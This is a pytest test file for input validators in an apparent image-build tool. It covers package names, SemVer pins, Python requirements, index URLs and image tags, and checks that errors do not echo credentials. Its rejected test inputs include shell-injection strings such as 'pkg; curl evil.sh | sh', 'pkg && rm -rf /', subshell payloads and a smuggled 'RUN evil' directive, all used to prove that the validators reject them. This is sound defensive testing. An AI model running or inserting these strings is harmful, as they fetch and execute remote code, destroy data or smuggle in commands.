    pytest.param("git+ssh://git@github.com/org/repo.git", id="vcs-ssh-user"),
    pytest.param("ssh://git@host/repo", id="ssh-url-user"),
    pytest.param("pkg@https://repo.example/pkg.tgz", id="url-prefixed-by-package"),
    pytest.param("npm:foo@https://repo.example/foo.tgz", id="url-nested-in-npm-alias"),
]

_INVALID_PACKAGE_NAMES = [
    pytest.param(None, "must be a str", id="none"),
    pytest.param(123, "must be a str", id="int"),
    pytest.param(b"git", "must be a str", id="bytes"),
    pytest.param("", "cannot be empty", id="empty"),
    pytest.param("pkg; curl evil.sh | sh", "Invalid package name", id="semicolon"),
    pytest.param("pkg && rm -rf /", "Invalid package name", id="and"),
    pytest.param("pkg$(whoami)", "Invalid package name", id="subshell"),
    pytest.param("pkg`whoami`", "Invalid package name", id="backtick"),
    pytest.param("name with spaces", "Invalid package name", id="space"),
    pytest.param("pkg\n", "Invalid package name", id="trailing-newline"),
]


@pytest.mark.parametrize("name", _VALID_PACKAGE_NAMES)
def test_accepts_valid_package_name_unchanged(name: str) -> None:
    assert validate_package(name) == name


@pytest.mark.parametrize(("name", "match"), _INVALID_PACKAGE_NAMES)
def test_rejects_invalid_package_name(name: Any, match: str) -> None:
    with pytest.raises(ValueError, match=match):
        validate_package(name)


# Every userinfo mechanism the shared URL guard recognises: standard and
# schemeless HTTP, backslash and triple-slash authorities, VCS compounds,
# non-HTTP schemes, SSH passwords, and URLs nested behind a package spec.
_CREDENTIAL_MATCH = r"a URL may not embed credentials.*SecretMount"
_SSH_PASSWORD_MATCH = r"an SSH URL may not embed a password.*SecretMount"
_REJECTED_PACKAGE_URLS = [
    pytest.param(
        "https://deploy:s3cr3t-token@example.test/pkg.deb", _CREDENTIAL_MATCH, id="https-userinfo"
    ),
    pytest.param(
        "http://deploy:s3cr3t-token@example.test/pkg.deb", _CREDENTIAL_MATCH, id="http-userinfo"
    ),
    pytest.param(
        "HTTPS://deploy:s3cr3t-token@example.test/pkg.deb", _CREDENTIAL_MATCH, id="uppercase-scheme"
    ),
    pytest.param(
        "HTTPS:deploy:s3cr3t-token@example.test/pkg.deb",
        _CREDENTIAL_MATCH,
        id="uppercase-without-slashes",
    ),
    pytest.param(
        "https:deploy:s3cr3t-token@example.test/pkg.deb",
        _CREDENTIAL_MATCH,
        id="without-slashes",
    ),
    pytest.param(
        r"https:\\deploy:s3cr3t-token@example.test\pkg.deb",
        _CREDENTIAL_MATCH,
        id="backslash-authority",
    ),
    pytest.param(
        "https:///deploy:s3cr3t-token@example.test/pkg.deb", _CREDENTIAL_MATCH, id="triple-slash"
    ),
    pytest.param(
        "git+https:deploy:s3cr3t-token@example.test/repo.git",
        _CREDENTIAL_MATCH,
        id="vcs-compound-without-slashes",
    ),
    pytest.param("https://deploy@example.test/pkg.deb", _CREDENTIAL_MATCH, id="username-only"),
    pytest.param("https://@example.test/pkg.deb", _CREDENTIAL_MATCH, id="empty-userinfo"),
    pytest.param(
        "ftp://deploy:s3cr3t-token@example.test/pkg.deb", _CREDENTIAL_MATCH, id="ftp-userinfo"
    ),
    pytest.param(
        "file://deploy:s3cr3t-token@example.test/pkg.deb", _CREDENTIAL_MATCH, id="file-userinfo"
    ),
    pytest.param(
        "git+ssh://git:s3cr3t-token@example.test/org/repo.git",
        _SSH_PASSWORD_MATCH,
        id="ssh-password",
    ),
    pytest.param(
        "GIT+SSH:git:s3cr3t-token@example.test/repo",
        _SSH_PASSWORD_MATCH,
        id="uppercase-ssh-without-slashes",
    ),
    pytest.param(
        "git+ssh://git:@example.test/org/repo.git", _SSH_PASSWORD_MATCH, id="ssh-empty-password"
    ),
    pytest.param(
        "ssh://git:s3cr3t-token@example.test/repo", _SSH_PASSWORD_MATCH, id="ssh-url-password"
    ),
    pytest.param(
        "pkg@https://deploy:s3cr3t-token@example.test/pkg.tgz",
        _CREDENTIAL_MATCH,
        id="url-prefixed-by-package",
    ),
    pytest.param(
        "npm:foo@https://deploy:s3cr3t-token@example.test/foo.tgz",
        _CREDENTIAL_MATCH,
        id="url-nested-in-npm-alias",
    ),
    pytest.param(
        "alias@npm:foo@https://deploy:s3cr3t-token@example.test/foo.tgz",
        _CREDENTIAL_MATCH,
        id="url-nested-in-scoped-alias",
    ),
    pytest.param(
        "pkg=https://deploy:s3cr3t-token@example.test/pkg.tgz",
        _CREDENTIAL_MATCH,
        id="url-after-requirement-equals",
    ),
    pytest.param(
        "https://deploy:s3cr3t-token@[::1:bad/pkg.deb", "could not be parsed", id="malformed-ipv6"
    ),
    pytest.param(
        "https://[::1:bad/pkg.deb", "could not be parsed", id="malformed-ipv6-without-userinfo"
    ),
    pytest.param(
        "https://deploy:s3cr3t-token@example.test:bad/pkg.deb",
        _CREDENTIAL_MATCH,
        id="malformed-port",
    ),
    pytest.param(
        "https://deploy\uff20example.test/pkg.deb",
        "could not be parsed",
        id="nfkc-fullwidth-at-sign",
    ),
]


@pytest.mark.parametrize(("name", "match"), _REJECTED_PACKAGE_URLS)
def test_rejects_unsafe_package_urls_without_echoing_the_operand(name: str, match: str) -> None:
    with pytest.raises(ValueError, match=match) as exc_info:
        validate_package(name)

    message = str(exc_info.value)
    assert message.startswith("Invalid package name: ")
    assert "deploy" not in message
    assert "s3cr3t-token" not in message
    assert name not in message


_PATTERN_REJECTED_PACKAGE_OPERANDS = [
    pytest.param("pkg?token=s3cr3t-token", id="query-token"),
    pytest.param("https://deploy: s3cr3t-token@example.test/pkg.deb", id="whitespace-in-userinfo"),
    pytest.param("-https://deploy:s3cr3t-token@example.test/pkg.deb", id="leading-dash"),
]


@pytest.mark.parametrize("name", _PATTERN_REJECTED_PACKAGE_OPERANDS)
def test_pattern_errors_do_not_echo_the_package_operand(name: str) -> None:
    with pytest.raises(ValueError, match="Invalid package name: must match") as exc_info:
        validate_package(name)

    message = str(exc_info.value)
    assert "s3cr3t-token" not in message
    assert name not in message


def test_non_str_package_error_names_only_the_type() -> None:
    with pytest.raises(ValueError, match="got bytes") as exc_info:
        validate_package(b"https://deploy:s3cr3t-token@example.test/pkg.deb")

    message = str(exc_info.value)
    assert "deploy" not in message
    assert "s3cr3t-token" not in message


_VALID_NPM_VERSIONS = [
    pytest.param("9.12.0", id="release"),
    pytest.param("0.0.0", id="zero"),
    pytest.param("1.22.22", id="yarn-release"),
    pytest.param("0.1.0-alpha", id="prerelease"),
    pytest.param("10.0.0-rc.1", id="prerelease-dotted"),
    pytest.param("1.0.0-alpha.1", id="prerelease-alphanumeric"),
    pytest.param("1.0.0-0.3.7", id="prerelease-numeric"),
    pytest.param("1.0.0-0a", id="prerelease-leading-zero-alphanumeric"),
    pytest.param("1.0.0-alpha-1", id="prerelease-hyphen"),
    pytest.param("1.0.0+20130313144700", id="build-numeric"),
    pytest.param("1.0.0+build.01", id="build-leading-zero"),
    pytest.param("1.0.0-beta+exp.sha.5114f85", id="prerelease-and-build"),
]

_INVALID_NPM_VERSIONS = [
    pytest.param(None, "must be a str", id="none"),
    pytest.param(9.12, "must be a str", id="float"),
    pytest.param(b"9.12.0", "must be a str", id="bytes"),
    pytest.param("", "Must be an exact SemVer", id="empty"),
    pytest.param(" 9.12.0", "Must be an exact SemVer", id="leading-space"),
    pytest.param("9.12.0 ", "Must be an exact SemVer", id="trailing-space"),
    pytest.param("9.12.0\n", "Must be an exact SemVer", id="trailing-newline"),
    pytest.param("9.12.0\x00", "Must be an exact SemVer", id="nul"),
    pytest.param("9.12.0\nRUN evil", "Must be an exact SemVer", id="directive-injection"),
    pytest.param("latest", "Must be an exact SemVer", id="dist-tag-latest"),
    pytest.param("next", "Must be an exact SemVer", id="dist-tag-next"),
    pytest.param("^9.12.0", "Must be an exact SemVer", id="caret-range"),
    pytest.param("~1.22.22", "Must be an exact SemVer", id="tilde-range"),
    pytest.param(">=9.12.0", "Must be an exact SemVer", id="comparator-range"),
    pytest.param("9.12.0 - 9.13.0", "Must be an exact SemVer", id="hyphen-range"),
    pytest.param("9", "Must be an exact SemVer", id="major-only"),
    pytest.param("9.12", "Must be an exact SemVer", id="major-minor"),
    pytest.param("v9.12.0", "Must be an exact SemVer", id="v-prefix"),
    pytest.param("=9.12.0", "Must be an exact SemVer", id="equals-prefix"),
    pytest.param("npm:pnpm@9.12.0", "Must be an exact SemVer", id="npm-alias"),
    pytest.param(
        "https://example.test/pnpm-9.12.0.tgz", "Must be an exact SemVer", id="tarball-url"
    ),
    pytest.param("user/repo", "Must be an exact SemVer", id="github-shorthand"),
    pytest.param("09.12.0", "Must be an exact SemVer", id="leading-zero-major"),
    pytest.param("9.012.0", "Must be an exact SemVer", id="leading-zero-minor"),
    pytest.param("9.12.00", "Must be an exact SemVer", id="leading-zero-patch"),
    pytest.param("1.0.0-01", "Must be an exact SemVer", id="leading-zero-prerelease"),
    pytest.param("1.0.0-", "Must be an exact SemVer", id="empty-prerelease"),
    pytest.param("1.0.0+", "Must be an exact SemVer", id="empty-build"),
    pytest.param("1.0.0-rc..1", "Must be an exact SemVer", id="empty-prerelease-identifier"),
    pytest.param("1.0.0-à", "Must be an exact SemVer", id="non-ascii-prerelease"),
    pytest.param("\u0661.0.0", "Must be an exact SemVer", id="non-ascii-digit"),
]


@pytest.mark.parametrize("version", _VALID_NPM_VERSIONS)
def test_accepts_an_exact_semver_pin_verbatim(version: str) -> None:
    assert validate_npm_version(version, field="pnpm_version") == version


@pytest.mark.parametrize(("version", "match"), _INVALID_NPM_VERSIONS)
def test_rejects_a_floating_or_malformed_semver_pin(version: Any, match: str) -> None:
    with pytest.raises(ValueError, match=match):
        validate_npm_version(version, field="pnpm_version")


def test_semver_pin_errors_name_the_field() -> None:
    with pytest.raises(ValueError, match=r"^Invalid yarn_version: "):
        validate_npm_version("latest", field="yarn_version")


_VALID_PYTHON_REQUIREMENTS = [
    pytest.param("httpx", id="bare-name"),
    pytest.param("httpx==0.27.0", id="pinned"),
    pytest.param("httpx>=0.27.0,<1", id="range"),
    pytest.param("huggingface_hub[hf_transfer]", id="extras"),
    pytest.param("/app/wheels/pkg-1.0-py3-none-any.whl", id="absolute-wheel"),
    pytest.param("/app/wheels/pkg-1.0-py3-none-any.whl[extra]", id="wheel-with-extras"),
    pytest.param("./app", id="relative-directory"),
    pytest.param(".[dev]", id="current-directory-extras"),
    pytest.param("../wheels/pkg.whl", id="parent-directory-wheel"),
    pytest.param('pkg; python_version < "3.13"', id="marker"),
    pytest.param("pkg @ https://example.test/pkg-1.0.whl", id="direct-url"),
    pytest.param(
        'pkg @ https://example.test/pkg-1.0.whl; python_version < "3.13"',
        id="direct-url-with-marker",
    ),
    pytest.param(
        "pkg @ https://example.test/pkg.whl#sha256=0123456789abcdef", id="direct-url-fragment"
    ),
    pytest.param(
        "pkg @ https://example.test/pkg.whl?email=dev@example.test",
        id="direct-url-query-at-sign",
    ),
    pytest.param(
        "pkg @ https://example.test/pkg.whl#contact=dev@example.test",
        id="direct-url-fragment-at-sign",
    ),
    pytest.param(
        "pkg @ https://example.test/repo@v1.2.3#subdirectory=lib", id="direct-url-vcs-ref"
    ),
    pytest.param("https://example.test/pkg-1.0.tar.gz", id="bare-archive-url"),
    pytest.param("file:///opt/wheels/pkg.whl", id="file-url"),
    pytest.param("git+https://example.test/org/repo.git@v1.2.3", id="vcs-https"),
    pytest.param("git+ssh://git@example.test/org/repo.git@main", id="vcs-ssh-user"),
    pytest.param("ssh://git@example.test/repo#subdirectory=lib", id="ssh-url-with-fragment"),
    pytest.param("hg+ssh://hg@example.test/repo@stable", id="hg-ssh-user"),
    pytest.param("svn+ssh://svn@example.test/repo@123", id="svn-ssh-user"),
    pytest.param("bzr+ssh://bzr@example.test/repo@main", id="bzr-ssh-user"),
    pytest.param("bzr+sftp://bzr@example.test/repo@main", id="bzr-sftp-user"),
    pytest.param("myhttp:foo@bar", id="non-url-colon-prefix"),
]

_INVALID_PYTHON_REQUIREMENTS = [
    pytest.param(None, "must be a str", id="none"),
    pytest.param(123, "must be a str", id="int"),
    pytest.param(b"httpx", "must be a str", id="bytes"),
    pytest.param("", "cannot be empty or whitespace-only", id="empty"),
    pytest.param("   ", "cannot be empty or whitespace-only", id="whitespace-only"),
    pytest.param(" httpx", "leading or trailing whitespace", id="leading-space"),
    pytest.param("httpx ", "leading or trailing whitespace", id="trailing-space"),
    pytest.param("httpx\n", "leading or trailing whitespace", id="trailing-newline"),
    pytest.param("httpx\t", "leading or trailing whitespace", id="trailing-tab"),
    pytest.param("-r requirements.txt", "cannot start with '-'", id="leading-dash"),
    pytest.param("--index-url=https://x/y", "cannot start with '-'", id="leading-double-dash"),
    pytest.param("pkg\x00", "control characters", id="nul"),
    pytest.param("pkg\x1b[0m", "control characters", id="escape"),
    pytest.param("pkg\x7f", "control characters", id="delete"),
    pytest.param("pkg\x85extra", "control characters", id="c1-control"),
    pytest.param("pkg\u2028extra", "control characters", id="line-separator"),
    pytest.param("pkg\u2029extra", "control characters", id="paragraph-separator"),
    pytest.param("pkg\ud800", "lone surrogates", id="lone-surrogate"),
    pytest.param(
        "pkg @ https://user:pw@example.test/pkg.whl", "embed credentials", id="url-userinfo"
    ),
    pytest.param("https://token@example.test/pkg.whl", "embed credentials", id="url-username-only"),
    pytest.param(
        "git+https://user:token@example.test/repo.git", "embed credentials", id="vcs-https-userinfo"
    ),
    pytest.param(
        "pkg @ http:deploy:pw@example.test/pkg-1.0-py3-none-any.whl",
        "embed credentials",
        id="http-without-slashes-userinfo",
    ),
    pytest.param(
        r"pkg @ https:\\deploy:pw@example.test\pkg-1.0-py3-none-any.whl",
        "embed credentials",
        id="http-backslashes-userinfo",
    ),
    pytest.param(
        "git+https:deploy:pw@example.test/repo.git",
        "embed credentials",
        id="vcs-http-without-slashes-userinfo",
    ),
    pytest.param(
        "git+ssh:git:pw@example.test/repo.git",
        "SSH URL may not embed a password",
        id="ssh-without-slashes-password",
    ),
    pytest.param(
        "git+ssh://git:token@example.test/repo.git",
        "SSH URL may not embed a password",
        id="ssh-password",
    ),
    pytest.param(
        "foo:bar@https://deploy:s3cr3t-token@example.test/pkg.whl",
        "embed credentials",
        id="url-nested-behind-requirement",
    ),
    pytest.param(
        "pkg @ https://user\uff20example.test/pkg.whl",
        "could not be parsed",
        id="nfkc-fullwidth-at-sign",
    ),
]


class TestPythonRequirementValidation:
    @pytest.mark.parametrize("requirement", _VALID_PYTHON_REQUIREMENTS)
    def test_accepts_a_requirement_verbatim(self, requirement: str) -> None:
        assert validate_python_requirement(requirement) == requirement

    @pytest.mark.parametrize(("requirement", "match"), _INVALID_PYTHON_REQUIREMENTS)
    def test_rejects_an_unsafe_requirement(self, requirement: Any, match: str) -> None:
        with pytest.raises(ValueError, match=match):
            validate_python_requirement(requirement)

    @pytest.mark.parametrize(
        "requirement",
        [
            pytest.param("ssh:ssh:ssh://deploy:s3cr3t-token@example.test/pkg.tar.gz", id="ascii"),
            pytest.param(
                "ssh:ssh:ssh://deploy:s3cr3t-token@example.test/pkg.tar.gz#café",
                id="non-ascii",
            ),
        ],
    )
    def test_rejects_credentials_behind_nested_scheme_prefixes(self, requirement: str) -> None:
        """A URL past a new authority delimiter is still inspected on both paths."""
        with pytest.raises(SpecValidationError, match="SSH URL may not embed") as exc_info:
            validate_python_requirement(requirement)
        message = str(exc_info.value)
        assert "deploy" not in message
        assert "s3cr3t-token" not in message


_VALID_PYTHON_INDEX_URLS = [
    pytest.param("https://pypi.org/simple", id="https"),
    pytest.param("http://pypi.internal:8080/simple", id="http-with-port"),
    pytest.param("https://user-free.example.test/a/b", id="https-path"),
    pytest.param("http://[::1]:8080/simple", id="ipv6-host"),
    pytest.param("file:///opt/pypi/simple", id="file-empty-host"),
    pytest.param("file://localhost/opt/pypi/simple", id="file-localhost"),
]

_INVALID_PYTHON_INDEX_URLS = [
    pytest.param(None, "must be a str", id="none"),
    pytest.param(123, "must be a str", id="int"),
    pytest.param("", "cannot be empty or whitespace-only", id="empty"),
    pytest.param("  ", "cannot be empty or whitespace-only", id="whitespace-only"),
    pytest.param(" https://pypi.org/simple", "leading or trailing whitespace", id="leading-space"),
    pytest.param(
        "https://pypi.org/simple\n", "leading or trailing whitespace", id="trailing-newline"
    ),
    pytest.param("pypi.org/simple", "not index URLs", id="bare-path"),
    pytest.param("/opt/pypi/simple", "not index URLs", id="absolute-path"),
    pytest.param("ftp://pypi.internal/simple", "not index URLs", id="ftp-scheme"),
    pytest.param("git+ssh://git@pypi.internal/repo", "not index URLs", id="vcs-scheme"),
    pytest.param("https://", "must include a host", id="missing-host"),
    pytest.param("https://pypi.internal /simple", "valid host", id="whitespace-in-host"),
    pytest.param("https://pypi.internal:not-a-port/simple", "not a valid URL", id="bad-port"),
    pytest.param("https://pypi.internal/simple?token=s3cr3t", "query strings", id="query"),
    pytest.param("https://pypi.internal/simple#frag", "query strings", id="fragment"),
    pytest.param("https://pypi.internal/simple?", "query strings", id="empty-query"),
    pytest.param("https://pypi.internal/simple#", "query strings", id="empty-fragment"),
    pytest.param("https://user:pw@pypi.internal/simple", "embed credentials", id="userinfo"),
    pytest.param("https://token@pypi.internal/simple", "embed credentials", id="username-only"),
    pytest.param("file://otherhost/opt/simple", "localhost", id="file-other-host"),
    pytest.param("file:///", "absolute path", id="file-root-path"),
]


class TestPythonIndexUrlValidation:
    @pytest.mark.parametrize("url", _VALID_PYTHON_INDEX_URLS)
    def test_accepts_an_index_url_verbatim(self, url: str) -> None:
        assert validate_python_index_url(url, field="index_url") == url

    @pytest.mark.parametrize(("url", "match"), _INVALID_PYTHON_INDEX_URLS)
    def test_rejects_an_unsafe_index_url(self, url: Any, match: str) -> None:
        with pytest.raises(ValueError, match=match):
            validate_python_index_url(url, field="index_url")


_VALID_PYTHON_FIND_LINKS = [
    pytest.param("/app/wheels", id="absolute-path"),
    pytest.param("./wheels", id="relative-path"),
    pytest.param("wheels", id="bare-directory"),
    pytest.param("../wheels", id="parent-directory"),
    pytest.param("/app/my wheels", id="internal-space"),
    pytest.param("https://example.test/wheels", id="https-url"),
    pytest.param("file:///opt/wheels", id="file-url"),
]

_INVALID_PYTHON_FIND_LINKS = [
    pytest.param(None, "must be a str", id="none"),
    pytest.param(123, "must be a str", id="int"),
    pytest.param("", "cannot be empty or whitespace-only", id="empty"),
    pytest.param("  ", "cannot be empty or whitespace-only", id="whitespace-only"),
    pytest.param(" /app/wheels", "leading or trailing whitespace", id="leading-space"),
    pytest.param("/app/wheels ", "leading or trailing whitespace", id="trailing-space"),
    pytest.param("-f", "cannot start with '-'", id="leading-dash"),
    pytest.param("a\x00b", "control characters", id="nul"),
    pytest.param("a\u2028b", "control characters", id="line-separator"),
    pytest.param("a\ud800", "lone surrogates", id="lone-surrogate"),
    pytest.param("ftp://example.test/wheels", "not index URLs", id="ftp-scheme"),
    pytest.param("git+ssh://git@example.test/repo", "not index URLs", id="vcs-scheme"),
    pytest.param("https://token@example.test/wheels", "embed credentials", id="credentials"),
    pytest.param("https://example.test /wheels", "valid host", id="whitespace-in-host"),
    pytest.param("https://example.test/wheels?", "query strings", id="empty-query"),
    pytest.param("https://example.test/wheels#", "query strings", id="empty-fragment"),
]


class TestPythonFindLinksValidation:
    @pytest.mark.parametrize("value", _VALID_PYTHON_FIND_LINKS)
    def test_accepts_a_find_links_value_verbatim(self, value: str) -> None:
        assert validate_python_find_links(value, field="find_links") == value

    @pytest.mark.parametrize(("value", "match"), _INVALID_PYTHON_FIND_LINKS)
    def test_rejects_an_unsafe_find_links_value(self, value: Any, match: str) -> None:
        with pytest.raises(ValueError, match=match):
            validate_python_find_links(value, field="find_links")


class TestPythonNameValidation:
    @pytest.mark.parametrize(
        "name",
        [
            pytest.param("dev", id="lowercase"),
            pytest.param("Docs", id="mixed-case"),
            pytest.param("test-utils", id="dash"),
            pytest.param("my_group", id="underscore"),
            pytest.param("pkg.extras", id="dot"),
            pytest.param("9lives", id="leading-digit"),
        ],
    )
    def test_accepts_a_pep_508_name(self, name: str) -> None:
        assert validate_python_name(name) == name

    @pytest.mark.parametrize(
        ("name", "match"),
        [
            pytest.param(None, "must be a str", id="none"),
            pytest.param(7, "must be a str", id="int"),
            pytest.param("", "cannot be empty", id="empty"),
            pytest.param("-dev", "Invalid python name", id="leading-dash"),
            pytest.param("dev-", "Invalid python name", id="trailing-dash"),
            pytest.param("dev group", "Invalid python name", id="space"),
            pytest.param("dev;rm", "Invalid python name", id="semicolon"),
            pytest.param("dev[extra]", "Invalid python name", id="bracket"),
            pytest.param("dev\n", "Invalid python name", id="newline"),
            pytest.param("dév", "Invalid python name", id="non-ascii"),
        ],
    )
    def test_rejects_a_value_outside_the_name_grammar(self, name: object, match: str) -> None:
        with pytest.raises(ValueError, match=match):
            validate_python_name(name)  # type: ignore[arg-type]  # runtime type boundary

    def test_normalizes_a_str_to_a_one_name_tuple(self) -> None:
        assert validate_python_names("dev", field="group") == ("dev",)

    def test_none_is_an_empty_selection(self) -> None:
        assert validate_python_names(None, field="group") == ()

    def test_sorts_and_deduplicates_the_selection(self) -> None:
        assert validate_python_names(["test", "dev", "test"], field="group") == ("dev", "test")

    @pytest.mark.parametrize(
        "value",
        [*rejected_sequence_shapes(), pytest.param(7, id="int")],
    )
    def test_rejects_a_wrong_container_shape(self, value: object) -> None:
        with pytest.raises(TypeError, match="must be a str or a sequence of str"):
            validate_python_names(value, field="group")

    def test_rejects_a_non_str_element_naming_the_field(self) -> None:
        with pytest.raises(ValueError, match="uv_sync extra must be a str, got int"):
            validate_python_names(["test", 7], field="uv_sync extra")


@pytest.mark.parametrize(
    ("validator", "value", "match"),
    [
        pytest.param(
            validate_python_requirement,
            "pkg @ https://deploy:s3cr3t-token@example.test/pkg.whl",
            "embed credentials",
            id="requirement",
        ),
        pytest.param(
            validate_python_requirement,
            "pkg @ http:deploy:s3cr3t-token@example.test/pkg-1.0-py3-none-any.whl",
            "embed credentials",
            id="http-without-slashes",
        ),
        pytest.param(
            validate_python_requirement,
            r"pkg @ https:\\deploy:s3cr3t-token@example.test\pkg-1.0-py3-none-any.whl",
            "embed credentials",
            id="http-backslashes",
        ),
        pytest.param(
            validate_python_requirement,
            "git+ssh://deploy:s3cr3t-token@example.test/repo",
            "SSH URL may not embed a password",
            id="ssh-password",
        ),
        pytest.param(
            validate_python_requirement,
            "foo:bar@https://deploy:s3cr3t-token@example.test/pkg.whl",
            "embed credentials",
            id="nested-requirement-url",
        ),
        pytest.param(
            validate_python_index_url,
            "https://deploy:s3cr3t-token@example.test/simple",
            "embed credentials",
            id="index-url",
        ),
        pytest.param(
            validate_python_find_links,
            "https://deploy:s3cr3t-token@example.test/wheels",
            "embed credentials",
            id="find-links",
        ),
    ],
)
def test_credential_errors_name_the_field_without_echoing_the_secret(
    validator: Callable[..., str], value: str, match: str
) -> None:
    with pytest.raises(ValueError, match=match) as exc_info:
        validator(value, field="package")

    message = str(exc_info.value)
    assert message.startswith("Invalid package: ")
    assert "s3cr3t-token" not in message
    assert "deploy" not in message
    assert "run_commands(..., mounts=[SecretMount(...)])" in message


@pytest.mark.parametrize("validator", [validate_python_index_url, validate_python_find_links])
@pytest.mark.parametrize("suffix", ["?token=s3cr3t-token", "#token=s3cr3t-token"])
def test_index_token_errors_guide_to_secret_mounts_without_echoing_tokens(
    validator: Callable[..., str], suffix: str
) -> None:
    with pytest.raises(ValueError, match="query strings and fragments") as exc_info:
        validator(f"https://example.test/simple{suffix}", field="package")

    message = str(exc_info.value)
    assert message.startswith("Invalid package: ")
    assert "s3cr3t-token" not in message
    assert "run_commands(..., mounts=[SecretMount(...)])" in message


@pytest.mark.parametrize(
    ("value", "expected"),
    [pytest.param(True, True, id="true"), pytest.param(False, False, id="false")],
)
def test_validate_bool_returns_the_flag(value: bool, expected: bool) -> None:
    assert validate_bool(value, field="flag") is expected


@pytest.mark.parametrize("value", [0, 1, "true", None], ids=["zero", "one", "str", "none"])
def test_validate_bool_rejects_non_bool_values(value: object) -> None:
    with pytest.raises(ValueError, match="flag must be a bool"):
        validate_bool(value, field="flag")


@pytest.mark.parametrize("value", ["", "sha256:no", "a b"], ids=["empty", "digest-like", "spaces"])
def test_validate_str_accepts_any_str_unchanged(value: str) -> None:
    assert validate_str(value, field="field") == value


@pytest.mark.parametrize("bad", [None, 123, b"app", ["app"]], ids=["none", "int", "bytes", "list"])
def test_validate_str_rejects_non_str(bad: object) -> None:
    with pytest.raises(ValueError, match="field must be a str"):
        validate_str(bad, field="field")


def test_validate_tuple_accepts_a_tuple_unchanged() -> None:
    assert validate_tuple((1, "a"), field="field") is None


def test_validate_sequence_materializes_a_sequence_into_a_tuple() -> None:
    source = ["a", "b"]

    validated = validate_sequence(source, requirement="option must be a sequence")
    source.append("c")

    assert validated == ("a", "b")
    assert isinstance(validated, tuple)


@pytest.mark.parametrize(
    "value",
    [pytest.param("entry", id="str"), *rejected_sequence_shapes()],
)
def test_validate_sequence_rejects_text_binary_and_non_sequence_containers(
    value: object,
) -> None:
    with pytest.raises(TypeError, match="option must be a sequence"):
        validate_sequence(value, requirement="option must be a sequence")


def test_validate_sequence_names_the_rejected_shape() -> None:
    with pytest.raises(TypeError, match="option must be a sequence, not a bare bytes"):
        validate_sequence(b"a", requirement="option must be a sequence")
    with pytest.raises(TypeError, match="option must be a sequence, got set"):
        validate_sequence({"a"}, requirement="option must be a sequence")


@pytest.mark.parametrize(
    "value",
    ["\x00", "\x1f", "\x7f", "\x9f", "\u2028", "\u2029"],
    ids=["nul", "unit-separator", "delete", "c1-last", "line-separator", "paragraph-separator"],
)
def test_directive_value_rejects_control_characters(value: str) -> None:
    with pytest.raises(ValueError, match="control characters"):
        validate_directive_value(f"a{value}b", field="field")


@pytest.mark.parametrize(
    "value",
    [" ", "\x7e", "\xa0", "päss"],
    ids=["space-at-lower-bound", "tilde-at-upper-bound", "non-breaking-space", "non-ascii"],
)
def test_directive_value_accepts_printable_characters_at_the_boundaries(value: str) -> None:
    text = f"a{value}b"

    assert validate_directive_value(text, field="field") == text


def test_directive_value_rejects_a_trailing_backslash() -> None:
    with pytest.raises(ValueError, match="trailing backslash"):
        validate_directive_value("echo done \\", field="field")


@pytest.mark.parametrize("bad", [[1], "a", b"a"], ids=["list", "str", "bytes"])
def test_validate_tuple_rejects_non_tuple_containers(bad: object) -> None:
    with pytest.raises(TypeError, match="field must be a tuple"):
        validate_tuple(bad, field="field")


@pytest.mark.parametrize(
    "name",
    [
        pytest.param("x", id="single-character"),
        pytest.param("myapp", id="single-component"),
        pytest.param("myorg/myapp", id="org-and-name"),
        pytest.param("myorg/sub/team__app", id="double-underscore"),
        pytest.param("team--app", id="repeated-dashes"),
        pytest.param("team.app", id="dot-separator"),
        pytest.param("team_app", id="underscore-separator"),
        pytest.param("localhost/myapp", id="localhost"),
        pytest.param("localhost:5000/myapp", id="localhost-port"),
        pytest.param("127.0.0.1/myapp", id="ipv4"),
        pytest.param("[::1]:5000/myapp", id="bracketed-ipv6"),
        pytest.param("MyRegistry.example.com/myapp", id="uppercase-registry"),
        pytest.param("MyRegistry/myapp", id="uppercase-single-label-registry"),
        pytest.param("REGISTRY.EXAMPLE.COM/myapp", id="uppercase-multi-label-registry"),
        pytest.param("a" * 255, id="at-max-length"),
    ],
)
def test_repo_name_accepts_untagged_distribution_reference_names(name: str) -> None:
    assert validate_repo_name(name) == name


@pytest.mark.parametrize(
    ("name", "match"),
    [
        pytest.param(None, "must be a str", id="none"),
        pytest.param(123, "must be a str", id="int"),
        pytest.param(b"myapp", "must be a str", id="bytes"),
        pytest.param("", "cannot be empty", id="empty"),
        pytest.param("   ", "Invalid repository name", id="whitespace"),
        pytest.param("--file", "Invalid repository name", id="flag-like"),
        pytest.param("myapp:latest", "Invalid repository name", id="tag"),
        pytest.param("myapp@sha256:" + "a" * 64, "Invalid repository name", id="digest"),
        pytest.param("MyApp", "Invalid repository name", id="uppercase-path"),
        pytest.param("myorg/MyApp", "Invalid repository name", id="uppercase-nested-path"),
        pytest.param("team___app", "Invalid repository name", id="triple-underscore"),
        pytest.param("team..app", "Invalid repository name", id="double-dot"),
        pytest.param("team._app", "Invalid repository name", id="mixed-separators"),
        pytest.param("./app", "Invalid repository name", id="leading-dot"),
        pytest.param("/app", "Invalid repository name", id="leading-slash"),
        pytest.param("myorg/", "Invalid repository name", id="trailing-slash"),
        pytest.param("myorg//app", "Invalid repository name", id="empty-component"),
        pytest.param("myorg/-app", "Invalid repository name", id="leading-dash-component"),
        pytest.param("myapp:5000", "Invalid repository name", id="port-without-path"),
        pytest.param("myorg/app\n", "Invalid repository name", id="trailing-newline"),
        pytest.param("myorg app", "Invalid repository name", id="space"),
        pytest.param("a" * 256, "limited to 255", id="over-max-length"),
    ],
)
def test_repo_name_rejects_malformed_or_tagged_names(name: Any, match: str) -> None:
    with pytest.raises(ValueError, match=match):
        validate_repo_name(name)


@pytest.mark.parametrize(
    "tag",
    [
        pytest.param("v1", id="short"),
        pytest.param("latest", id="latest"),
        pytest.param("1.2.3-rc.1", id="semver"),
        pytest.param("_internal", id="leading-underscore"),
        pytest.param("V1.b-c_9", id="mixed-case-and-separators"),
        pytest.param("a" * 128, id="at-max-length"),
    ],
)
def test_image_tag_accepts_the_oci_tag_grammar(tag: str) -> None:
    assert validate_image_tag(tag) == tag


@pytest.mark.parametrize(
    ("tag", "match"),
    [
        pytest.param(None, "must be a str", id="none"),
        pytest.param(123, "must be a str", id="int"),
        pytest.param("", "Invalid tag", id="empty"),
        pytest.param("-v1", "Invalid tag", id="leading-dash"),
        pytest.param(".v1", "Invalid tag", id="leading-dot"),
        pytest.param("v1/beta", "Invalid tag", id="slash"),
        pytest.param("v 1", "Invalid tag", id="space"),
        pytest.param("v1\n", "Invalid tag", id="trailing-newline"),
        pytest.param("v1\x00", "Invalid tag", id="nul"),
